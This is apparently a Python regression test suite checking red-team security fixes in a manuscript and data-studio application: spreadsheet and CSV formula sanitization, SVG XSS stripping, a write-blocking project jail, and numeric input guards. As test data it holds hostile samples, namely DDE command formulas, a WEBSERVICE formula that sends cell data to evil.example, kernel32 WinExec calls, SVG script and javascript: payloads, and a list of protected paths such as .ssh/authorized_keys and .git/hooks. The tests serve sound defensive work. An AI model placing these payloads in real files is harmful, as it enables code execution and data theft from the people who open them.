"""
Red-Team Round 1 Security, Data Studio & Offline AI Regression Suite.

Covers all 10 confirmed Round 1 fixes permanently:
  1. [CRITICAL #5]  XlsxExporter formula-injection & DDE/exfiltration blocking;
                    TableExporter.to_csv / to_tsv safe-by-default formula sanitization.
  2. [HIGH #8]      ManuscriptInteraction project-jail hardening (protected dirs at any
                    depth case-insensitively, dotfiles, extensionless files, code gate).
  3. [HIGH #10]     vector_scale_presets SVG XSS sanitization (elements, on*, href schemes).
  4. [HIGH #14]     StatDistributions finite/positive domain guards & ExcelEngine.IRR guards.
  5. [HIGH #15]     _MAX_CUSTOM_SKILL_BYTES (64 KiB UTF-8) cap in save & parse paths.
  6. [HIGH #16]     Finite guards on int(float(...)) across knime_pipeline, smart_diagrams,
                    and mermaid_renderer.
  7. [MEDIUM #19]   render_smartart_svg finite positive width/height validation.
  8. [MEDIUM #20]   ManuscriptInteraction._safe_finite_int offset/index validation.
  9. [MEDIUM #22]   Raster header axis/pixel caps (PNG 2^31, BMP INT32_MIN) &
                    audit_svg_optical_legibility FAIL on invalid viewBox / negative dims.
 10. [MEDIUM #24]   Zero silent `except: pass` across all 13 owned modules + zero-PHI hygiene.
"""

from __future__ import annotations

import ast
import os
import pathlib
import re
import struct
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
import zipfile
import zlib
from unittest import mock

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from multi_writer.ai.skills import (
    ManuscriptEditAction,
    ManuscriptInteraction,
    OfflineAISkill,
    SkillRegistry,
    _MAX_CUSTOM_SKILL_BYTES,
    parse_custom_skill_markdown,
)
from multi_writer.core.security import SecurityError
from multi_writer.data_studio.calc_workbook import CalcWorkbook
from multi_writer.data_studio.dataset import TabularDataset
from multi_writer.data_studio.knime_pipeline import (
    TypeCastNode,
    safe_eval_row_expression,
)
from multi_writer.data_studio.smart_diagrams import SmartDiagramEngine
from multi_writer.data_studio.stat_engine import ExcelEngine, StatDistributions
from multi_writer.data_studio.table_exporter import TableExporter
from multi_writer.data_studio.vector_scale_presets import (
    audit_svg_optical_legibility,
    check_effective_raster_dpi,
    read_image_dimensions,
    scale_svg_for_medium,
)
from multi_writer.data_studio.xlsx_export import XlsxExporter
from multi_writer.export.flowsketch_smartart import render_smartart_svg
from multi_writer.export.mermaid_renderer import _sample_svg_path_points


def _make_png_header(width: int, height: int) -> bytes:
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr_data = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    ihdr_crc = zlib.crc32(b"IHDR" + ihdr_data) & 0xFFFFFFFF
    ihdr = struct.pack(">I", len(ihdr_data)) + b"IHDR" + ihdr_data + struct.pack(">I", ihdr_crc)
    iend_crc = zlib.crc32(b"IEND") & 0xFFFFFFFF
    iend = struct.pack(">I", 0) + b"IEND" + struct.pack(">I", iend_crc)
    return sig + ihdr + iend


def _make_bmp_header(width: int, raw_height: int) -> bytes:
    dib = struct.pack("<IiiHHIIiiII", 40, width, raw_height, 1, 24, 0, 0, 2835, 2835, 0, 0)
    file_size = 14 + len(dib)
    hdr = b"BM" + struct.pack("<IHHI", file_size, 0, 0, 14 + len(dib))
    return hdr + dib


class TestRT1Break05SpreadsheetFormulaInjection(unittest.TestCase):
    """[CRITICAL #5] XLSX formula promotion / DDE blocking and CSV/TSV safe defaults."""

    def test_workbook_plain_text_cell_never_upgraded_to_formula_tag(self):
        wb = CalcWorkbook("InjectionTest")
        sh = wb.get_sheet("Sheet1")
        sh.set_cell(0, 0, "Label")
        sh.set_cell(0, 1, "Value")
        # Plain text cell (formula=None) with hostile DDE string
        sh.set_cell(1, 0, "=CMD|'/C calc'!A0", formula=None)
        sh.set_cell(1, 1, 10)
        sh.set_cell(2, 0, "Total")
        sh.set_cell(2, 1, None, formula="=SUM(B2:B2)")

        with tempfile.TemporaryDirectory(prefix="mw_rt1_xlsx_") as td:
            out_path = os.path.join(td, "wb_safe.xlsx")
            XlsxExporter.export_workbook_to_xlsx(wb, out_path)
            with zipfile.ZipFile(out_path, "r") as zf:
                sheet_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
                ss_xml = zf.read("xl/sharedStrings.xml").decode("utf-8")
            self.assertIn("<f>SUM(B2:B2)</f>", sheet_xml)
            self.assertNotIn("CMD", sheet_xml)
            self.assertIn("=CMD|'/C calc'!A0", ss_xml)

    def test_dangerous_dde_and_exfiltration_formulas_blocked_by_default(self):
        hostile_formulas = [
            "=CMD|'/C calc'!A0",
            "=MSEXCEL|'\\..\\..\\..\\Windows\\System32\\cmd.exe /c calc'!''",
            '=WEBSERVICE("https://evil.example/leak?x="&A1)',
            '=HYPERLINK("https://evil.example", "Click")',
            '=IMPORTXML("https://evil.example/x", "//a")',
            '=RTD("progid",,"topic")',
            '=CALL("kernel32","WinExec","JCJ","calc",1)',
            '=REGISTER.ID("kernel32","WinExec","JCJ")',
            "=UnknownSheet!A1",
            "='\\\\attacker\\share\\[evil.xlsx]Sheet1'!A1",
            "=CMD!'/C calc'",
        ]
        formulas_map = {(idx, 0): f for idx, f in enumerate(hostile_formulas)}
        formulas_map[(len(hostile_formulas), 0)] = "=SUM(B2:B3)"
        formulas_map[(len(hostile_formulas) + 1, 0)] = "=OtherSheet!A1*2"

        sheets = {
            "Main": {
                "columns": ["Expr", "Num"],
                "rows": [[None, 10] for _ in range(len(hostile_formulas) + 2)],
                "formulas": formulas_map,
            },
            "OtherSheet": {
                "columns": ["V"],
                "rows": [[5]],
            },
        }
        with tempfile.TemporaryDirectory(prefix="mw_rt1_dde_") as td:
            safe_path = os.path.join(td, "blocked.xlsx")
            XlsxExporter.export_sheets_to_xlsx(sheets, safe_path)
            with zipfile.ZipFile(safe_path, "r") as zf:
                ws_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            # Only the 2 legitimate formulas (SUM and internal cross-sheet ref) emit <f>
            f_tags = re.findall(r"<f>(.*?)</f>", ws_xml)
            self.assertEqual(f_tags, ["SUM(B2:B3)", "OtherSheet!A1*2"])

            # Explicit opt-in allow_dangerous_formulas=True still works if deliberately requested
            optin_path = os.path.join(td, "optin.xlsx")
            XlsxExporter.export_sheets_to_xlsx(
                {
                    "Main": {
                        "columns": ["Link"],
                        "rows": [[None]],
                        "formulas": {(0, 0): '=HYPERLINK("https://example.org", "Doc")'},
                    }
                },
                optin_path,
                allow_dangerous_formulas=True,
            )
            with zipfile.ZipFile(optin_path, "r") as zf:
                opt_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertIn("HYPERLINK(", opt_xml)

    def test_csv_and_tsv_sanitize_formulas_by_default_preserving_signed_numbers(self):
        ds = TabularDataset(
            name="Mixed",
            columns=["Expr", "NegNum", "PosNum", "SciNum", "Plain"],
            rows=[
                ["=CMD|'/C calc'!A0", "-3.14", "+1.5", "-1.2e-4", "safe"],
                ["@SUM(1+1)*cmd|'/C calc'!A0", -42, 7.5, "+2.5e3", "ok"],
                ["+CMD|'/C calc'!A0", "-2+3+cmd|'/C calc'!A0", "\t=1+1", "\r=2+2", "  =EVIL()"],
            ],
        )
        csv_out = TableExporter.to_csv(ds)
        tsv_out = TableExporter.to_tsv(ds)

        for out in (csv_out, tsv_out):
            # Dangerous formula-like cells neutralized with leading apostrophe
            self.assertIn("'=CMD|'/C calc'!A0", out)
            self.assertIn("'@SUM(1+1)*cmd|'/C calc'!A0", out)
            self.assertIn("'+CMD|'/C calc'!A0", out)
            self.assertIn("'-2+3+cmd|'/C calc'!A0", out)
            self.assertIn("'\t=1+1", out)
            self.assertIn("'\r=2+2", out)
            self.assertIn("'  =EVIL()", out)
            # Pure signed numeric values remain clean (NOT prefixed with ')
            self.assertNotIn("'-3.14", out)
            self.assertNotIn("'+1.5", out)
            self.assertNotIn("'-1.2e-4", out)
            self.assertNotIn("'+2.5e3", out)
            self.assertIn("-3.14", out)
            self.assertIn("+1.5", out)

        # Explicit opt-out still honors sanitize_formulas=False
        raw_csv = TableExporter.to_csv(ds, sanitize_formulas=False)
        self.assertIn("=CMD|'/C calc'!A0", raw_csv)
        self.assertNotIn("'=CMD|'/C calc'!A0", raw_csv)


class TestRT1Break08And15And20SkillsHardening(unittest.TestCase):
    """[HIGH #8, HIGH #15, MEDIUM #20] Project jail, 64 KiB custom skill cap, and finite offsets."""

    def test_project_jail_blocks_nested_protected_dirs_dotfiles_extensionless_and_code(self):
        with tempfile.TemporaryDirectory(prefix="mw_rt1_jail_") as td:
            inter = ManuscriptInteraction(project_root=td)
            act = ManuscriptEditAction(action_type="insert_block", mode="direct", new_text="payload")

            blocked_paths = [
                ".git/config",
                ".GIT/hooks/pre-commit",
                "nested/sub/.git/hooks/post-checkout",
                "nested/.Git/HEAD",
                "deep/.multi_writer_snapshots/fake.md",
                "sub/.MULTI_WRITER_SNAPSHOTS/fake.md",
                ".hg/hgrc",
                "sub/.hg/hgrc",
                ".svn/entries",
                "sub/.svn/wc.db",
                ".ssh/authorized_keys",
                "home/.ssh/config.txt",
                ".gnupg/gpg.conf",
                "sub/.gnupg/secring.txt",
                ".bashrc",
                ".profile",
                ".env",
                ".env.md",
                "sub/.hidden.md",
                "Makefile",
                "Dockerfile",
                "scripts/run_me",
                "labbench/analysis.py",
                "labbench/stats.r",
                "scripts/deploy.sh",
                "scripts/win.bat",
                "scripts/win.ps1",
                "web/app.js",
            ]
            for rel in blocked_paths:
                with self.subTest(blocked=rel):
                    with self.assertRaises(SecurityError, msg=f"Should have blocked {rel}"):
                        inter.apply_direct_with_snapshot_undo("orig", act, rel_path=rel)

            # Safe document extensions continue working 100%
            for rel in (
                "chapters/ch1.md",
                "chapters/ch2.tex",
                "notes/readme.txt",
                "refs/lib.bib",
                "data/scores.csv",
                "meta/config.json",
            ):
                with self.subTest(allowed=rel):
                    res = inter.apply_direct_with_snapshot_undo("initial", act, rel_path=rel)
                    self.assertTrue(res["success"])
                    self.assertTrue(os.path.isfile(os.path.join(td, rel)))

            # Executable script writes succeed ONLY with explicit allow_code_writes=True (and undo works!)
            res_py = inter.apply_direct_with_snapshot_undo(
                "x = 1\n", act, rel_path="labbench/analysis.py", allow_code_writes=True
            )
            self.assertTrue(res_py["success"])
            undone = inter.undo_last(snapshot_id=res_py["snapshot_id"])
            self.assertTrue(undone["success"])
            self.assertEqual(undone["restored_text"], "x = 1\n")

    def test_custom_skill_size_cap_enforced_in_parse_and_save(self):
        oversized_ascii = "---\nname: Big\n---\n" + ("A" * (_MAX_CUSTOM_SKILL_BYTES + 1))
        with self.assertRaises(ValueError):
            parse_custom_skill_markdown(oversized_ascii, "too_big")

        # Multi-byte UTF-8: fewer than 65,536 characters, but > 65,536 UTF-8 bytes!
        oversized_utf8 = "---\nname: Utf8Big\n---\n" + ("\u2603" * 25_000)
        self.assertLess(len(oversized_utf8), _MAX_CUSTOM_SKILL_BYTES)
        self.assertGreater(len(oversized_utf8.encode("utf-8")), _MAX_CUSTOM_SKILL_BYTES)
        with self.assertRaises(ValueError):
            parse_custom_skill_markdown(oversized_utf8, "too_big_utf8")

        with tempfile.TemporaryDirectory(prefix="mw_rt1_skillcap_") as td:
            big_skill = OfflineAISkill(
                skill_id="oversized_custom",
                name="Oversized Skill",
                description="Too large",
                system_prompt="X" * (_MAX_CUSTOM_SKILL_BYTES + 100),
                builtin=False,
            )
            with self.assertRaises(ValueError):
                SkillRegistry.save_custom_skill(td, big_skill)
            # Must not have written the file to disk
            self.assertFalse(os.path.exists(os.path.join(td, "ai_skills", "oversized_custom.md")))

            # Valid <= 64 KiB custom skill still saves & parses cleanly
            ok_skill = OfflineAISkill(
                skill_id="valid_custom",
                name="Valid Skill",
                description="Compact custom skill",
                system_prompt="Check clarity concisely.",
                builtin=False,
            )
            saved = SkillRegistry.save_custom_skill(td, ok_skill)
            self.assertTrue(os.path.isfile(saved))
            parsed = parse_custom_skill_markdown(pathlib.Path(saved).read_text(encoding="utf-8"), "valid_custom")
            self.assertEqual(parsed.name, "Valid Skill")

    def test_manuscript_interaction_replace_range_rejects_nonfinite_bool_and_non_int(self):
        inter = ManuscriptInteraction()
        text = "Hello world\n\nSecond paragraph."
        bad_vals = (float("nan"), float("inf"), float("-inf"), True, False, 1.5, "3")
        for bad in bad_vals:
            with self.subTest(bad_start=bad):
                with self.assertRaises(ValueError):
                    inter.replace_range(text, bad, 5, "Hi")  # type: ignore[arg-type]
            with self.subTest(bad_end=bad):
                with self.assertRaises(ValueError):
                    inter.replace_range(text, 0, bad, "Hi")  # type: ignore[arg-type]
            with self.subTest(bad_para=bad):
                with self.assertRaises(ValueError):
                    inter.rewrite_paragraph(text, bad, "New")  # type: ignore[arg-type]
            with self.subTest(bad_offset=bad):
                with self.assertRaises(ValueError):
                    inter.insert_block(text, "Block", position="at_offset", offset=bad)  # type: ignore[arg-type]

        # Valid integer indices continue working cleanly
        ok = inter.replace_range(text, 0, 5, "Greetings")
        self.assertTrue(ok["text"].startswith("Greetings world"))


class TestRT1Break10And22VectorScalePresets(unittest.TestCase):
    """[HIGH #10, MEDIUM #22] SVG XSS sanitization, raster dimension caps, and SVG geometry audit."""

    def test_scale_svg_strips_xss_elements_events_and_dangerous_hrefs(self):
        hostile_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            'viewBox="0 0 200 100" onload="alert(1)" ONMOUSEOVER="pwn()">'
            "<defs><linearGradient id=\"g1\"/></defs>"
            "<script>alert('xss')</script>"
            "<svg:script xmlns:svg='http://www.w3.org/2000/svg'>alert('ns')</svg:script>"
            "<set attributeName='href' to='javascript:alert(6)'/>"
            "<animate attributeName='xlink:href' values='javascript:alert(7)'/>"
            "<foreignObject><body><img src='x' onerror='alert(2)'/></body></foreignObject>"
            "<iframe src='https://evil.example'/>"
            "<object data='evil.swf'/>"
            "<embed src='evil.swf'/>"
            "<applet code='Evil.class'/>"
            '<a href="javascript:alert(3)"><rect width="10" height="10" onclick="evil()"/></a>'
            '<a xlink:href="  java\tscript:alert(4)"><text x="5" y="20" font-size="10pt">T</text></a>'
            '<a href="data:text/html,&lt;script&gt;alert(5)&lt;/script&gt;"><circle r="5"/></a>'
            '<a xlink:href="vbscript:msgbox(1)"><circle r="5"/></a>'
            '<use xlink:href="#g1"/>'
            '<a href="https://example.org/paper"><text x="10" y="50" font-size="10pt">SafeLink</text></a>'
            "</svg>"
        )
        cleaned = scale_svg_for_medium(hostile_svg, "business_card")
        low = cleaned.lower()
        for bad in (
            "<script",
            "<set",
            "<animate",
            "foreignobject",
            "<iframe",
            "<object",
            "<embed",
            "<applet",
            "onload=",
            "onmouseover=",
            "onclick=",
            "onerror=",
            "javascript:",
            "data:text/html",
            "vbscript:",
        ):
            self.assertNotIn(bad, low, f"XSS payload survived sanitization: {bad}")
        # Safe internal fragment and https links preserved
        self.assertIn("#g1", cleaned)
        self.assertIn("https://example.org/paper", cleaned)

    def test_raster_header_caps_reject_extreme_png_and_bmp_int32_min(self):
        # PNG 2^31 x 2^31 -> ValueError
        huge_png = _make_png_header(1 << 31, 1 << 31)
        with self.assertRaises(ValueError):
            read_image_dimensions(huge_png)

        # PNG axis > 100,000 -> ValueError
        wide_png = _make_png_header(100_001, 100)
        with self.assertRaises(ValueError):
            read_image_dimensions(wide_png)

        # PNG total pixels > 1,000,000,000 (50,000 x 50,000 = 2.5B) -> ValueError
        gigapixel_png = _make_png_header(50_000, 50_000)
        with self.assertRaises(ValueError):
            read_image_dimensions(gigapixel_png)

        # BMP 100 x -2^31 (INT32_MIN overflow) -> ValueError
        int32_min_bmp = _make_bmp_header(100, -(1 << 31))
        with self.assertRaises(ValueError):
            read_image_dimensions(int32_min_bmp)

        # Tuple dims in check_effective_raster_dpi also enforce caps
        with self.assertRaises(ValueError):
            check_effective_raster_dpi((50_000, 50_000), 100.0, 100.0, "a4_thesis")

        # Valid large ISO A0 image (10,000 x 14,100) continues to pass
        valid_png = _make_png_header(10_000, 14_100)
        self.assertEqual(read_image_dimensions(valid_png), (10_000, 14_100, "PNG"))

    def test_audit_svg_optical_legibility_fails_on_degenerate_viewbox_or_negative_dims(self):
        bad_svgs = [
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 0 0"><text font-size="12pt">Hi</text></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 -100 50"><text font-size="12pt">Hi</text></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg" width="-100mm" height="55mm" viewBox="0 0 200 100"><text font-size="12pt">Hi</text></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg" width="85mm" height="0mm" viewBox="0 0 200 100"><text font-size="12pt">Hi</text></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg" width="nan" height="55mm" viewBox="0 0 200 100"><text font-size="12pt">Hi</text></svg>',
        ]
        for svg in bad_svgs:
            with self.subTest(svg=svg[:70]):
                rep = audit_svg_optical_legibility(svg, "business_card")
                self.assertEqual(rep.status, "FAIL")
                self.assertFalse(rep.passed)
                self.assertGreaterEqual(len(rep.warnings), 1)


class TestRT1Break14StatEngineHardening(unittest.TestCase):
    """[HIGH #14] Finite/positive guards on StatDistributions and ExcelEngine.IRR."""

    def test_distributions_reject_nan_inf_and_invalid_parameters(self):
        nan = float("nan")
        inf = float("inf")
        ninf = float("-inf")

        for bad in (nan, inf, ninf, True):
            with self.assertRaises(ValueError):
                StatDistributions.pt(1.0, bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pt(bad, 5.0)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pchisq(1.0, bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pchisq(bad, 5.0)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pf(1.0, bad, 5.0)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pf(1.0, 5.0, bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pf(bad, 5.0, 5.0)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pnorm(1.0, sd=bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pnorm(1.0, mean=bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.pnorm(bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.qnorm(0.5, sd=bad)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                StatDistributions.qnorm(bad)  # type: ignore[arg-type]

        # Valid calls remain exact
        self.assertAlmostEqual(StatDistributions.pnorm(0.0), 0.5, places=6)
        self.assertAlmostEqual(StatDistributions.pt(0.0, 10.0), 0.5, places=6)
        self.assertGreater(StatDistributions.pchisq(3.8415, 1.0), 0.94)
        self.assertGreater(StatDistributions.pf(5.0, 2.0, 10.0), 0.95)

    def test_excel_irr_rejects_empty_single_sign_and_nonfinite_cashflows(self):
        for bad_flows in (
            [],
            [-100.0],
            [100.0, 200.0, 300.0],
            [-100.0, -200.0],
            [0.0, 0.0, 0.0],
            [-100.0, float("nan"), 200.0],
            [-100.0, float("inf"), 200.0],
        ):
            with self.subTest(flows=bad_flows):
                with self.assertRaises(ValueError):
                    ExcelEngine.IRR(bad_flows)

        with self.assertRaises(ValueError):
            ExcelEngine.IRR([-1000.0, 300.0, 420.0, 680.0], guess=float("nan"))

        # Valid cashflows converge accurately
        irr = ExcelEngine.IRR([-1000.0, 300.0, 420.0, 680.0])
        self.assertAlmostEqual(irr, 0.1609, places=2)


class TestRT1Break16And19FiniteIntAndSmartArtGuards(unittest.TestCase):
    """[HIGH #16, MEDIUM #19] Safe int(float(...)) guards and SmartArt dimension validation."""

    def test_knime_safe_eval_and_type_cast_handle_nan_and_inf_cleanly(self):
        for expr, env in (
            ("int(x)", {"x": float("nan")}),
            ("int(x)", {"x": float("inf")}),
            ("int(x)", {"x": float("-inf")}),
            ("int(x)", {"x": "1e400"}),
            ("float(x)", {"x": float("nan")}),
            ("round(x, 2)", {"x": float("inf")}),
        ):
            with self.subTest(expr=expr, env=env):
                with self.assertRaises(ValueError):
                    safe_eval_row_expression(expr, env)

        ds = TabularDataset(
            "CastTest",
            ["val"],
            [[float("nan")], [float("inf")], [float("-inf")], ["1e400"], ["42.7"], [True]],
        )
        int_node = TypeCastNode("n1", config={"column": "val", "target_type": "int", "default": -1})
        out_int = int_node.execute([ds])
        self.assertEqual([r[0] for r in out_int.rows], [-1, -1, -1, -1, 42, -1])

        flt_node = TypeCastNode("n2", config={"column": "val", "target_type": "float", "default": 0.0})
        out_flt = flt_node.execute([ds])
        self.assertEqual([r[0] for r in out_flt.rows], [0.0, 0.0, 0.0, 0.0, 42.7, 0.0])

    def test_smart_diagrams_png_fallback_handles_nonfinite_svg_dimensions(self):
        hostile_svg = '<svg xmlns="http://www.w3.org/2000/svg" width="inf" height="nan"><rect width="10" height="10"/></svg>'
        with tempfile.TemporaryDirectory(prefix="mw_rt1_sd_") as td:
            out_png = os.path.join(td, "fallback.png")
            # Force pure-Python fallback path cleanly by making svg_vector unavailable
            with mock.patch.dict(sys.modules, {"multiwriter.docx_engine.svg_vector": None}):
                saved = SmartDiagramEngine.export_png_600dpi(hostile_svg, out_png, dpi=float("nan"))  # type: ignore[arg-type]
            self.assertTrue(os.path.isfile(saved))
            w, h, fmt = read_image_dimensions(pathlib.Path(saved).read_bytes())
            self.assertEqual((w, h, fmt), (840, 480, "PNG"))

    def test_mermaid_sample_svg_path_points_handles_overflow_arc_and_coords(self):
        # 1e400 parses as inf in Python float(); must NOT raise OverflowError on int(float(...))
        pts, closed = _sample_svg_path_points("M 0 0 A 10 10 0 1e400 1e400 50 50 L 100 100 Z")
        self.assertTrue(closed)
        self.assertIn((0.0, 0.0), pts)
        self.assertIn((100.0, 100.0), pts)
        self.assertTrue(all(abs(x) < 1e300 and abs(y) < 1e300 for x, y in pts))

    def test_flowsketch_smartart_rejects_nonfinite_bool_and_nonpositive_dims(self):
        for bad in (float("nan"), float("inf"), float("-inf"), True, False, 0, -50, 10**400):
            with self.subTest(bad_width=bad):
                with self.assertRaises(ValueError):
                    render_smartart_svg("chevron_process", "- A\n- B", width=bad)  # type: ignore[arg-type]
            with self.subTest(bad_height=bad):
                with self.assertRaises(ValueError):
                    render_smartart_svg("chevron_process", "- A\n- B", height=bad)  # type: ignore[arg-type]

        ok_svg = render_smartart_svg("chevron_process", "- A\n- B", width=800, height=320)
        root = ET.fromstring(ok_svg)
        self.assertEqual(root.attrib.get("width"), "800")
        self.assertEqual(root.attrib.get("height"), "320")


class TestRT1Break24AstAndPrivacyHygiene(unittest.TestCase):
    """[MEDIUM #24] Zero silent `except: pass` blocks and zero forbidden tokens across owned files."""

    OWNED_FILES = (
        "multi_writer/data_studio/xlsx_export.py",
        "multi_writer/data_studio/table_exporter.py",
        "multi_writer/ai/skills.py",
        "multi_writer/data_studio/vector_scale_presets.py",
        "multi_writer/data_studio/stat_engine.py",
        "multi_writer/data_studio/knime_pipeline.py",
        "multi_writer/data_studio/smart_diagrams.py",
        "multi_writer/export/mermaid_renderer.py",
        "multi_writer/export/flowsketch_smartart.py",
        "multi_writer/analysis/grammar.py",
        "multi_writer/analysis/nlp_context.py",
        "multi_writer/core/knowledge_graph.py",
        "multi_writer/core/project_health.py",
        "tests/test_rt1_security_data_ai.py",
    )

    def test_zero_silent_except_pass_and_zero_forbidden_identifiers(self):
        forbidden = re.compile("|".join(["EG" + "AF", "EG" + "AN", "D3" + "S"]))
        for rel in self.OWNED_FILES:
            src = (REPO_ROOT / rel).read_text(encoding="utf-8")
            tree = ast.parse(src, filename=rel)
            for node in ast.walk(tree):
                if isinstance(node, ast.ExceptHandler):
                    self.assertFalse(
                        len(node.body) == 1 and isinstance(node.body[0], ast.Pass),
                        f"Silent except: pass found at {rel}:{node.lineno}",
                    )
            self.assertIsNone(
                forbidden.search(src),
                f"Forbidden identifier literal found in {rel}",
            )


if __name__ == "__main__":
    unittest.main()
